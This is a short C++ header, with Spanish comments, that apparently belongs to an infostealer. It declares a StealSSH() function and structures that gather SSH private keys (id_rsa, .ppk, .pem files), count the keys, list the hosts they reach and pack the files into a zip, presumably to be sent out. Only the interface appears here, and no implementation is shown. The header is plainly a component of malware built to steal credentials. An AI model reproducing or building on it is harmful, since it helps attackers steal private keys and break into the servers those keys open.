#pragma once
#include <string>
#include <vector>
#include <cstdint>

struct SshFile {
    std::string rel;                 // "SSH/OpenSSH/id_rsa" (separador '\\', package lo normaliza)
    std::vector<uint8_t> data;
};

struct SshOut {
    bool found = false;
    int nfiles = 0;                  // ficheros metidos al zip
    int nkeys = 0;                   // claves privadas detectadas (id_*, *.ppk, *.pem)
    int nhosts = 0;                  // hosts únicos extraídos (preview)
    std::vector<std::string> hosts;  // preview (max ~10)
    std::vector<SshFile> files;
    std::string summary;
};

SshOut StealSSH();
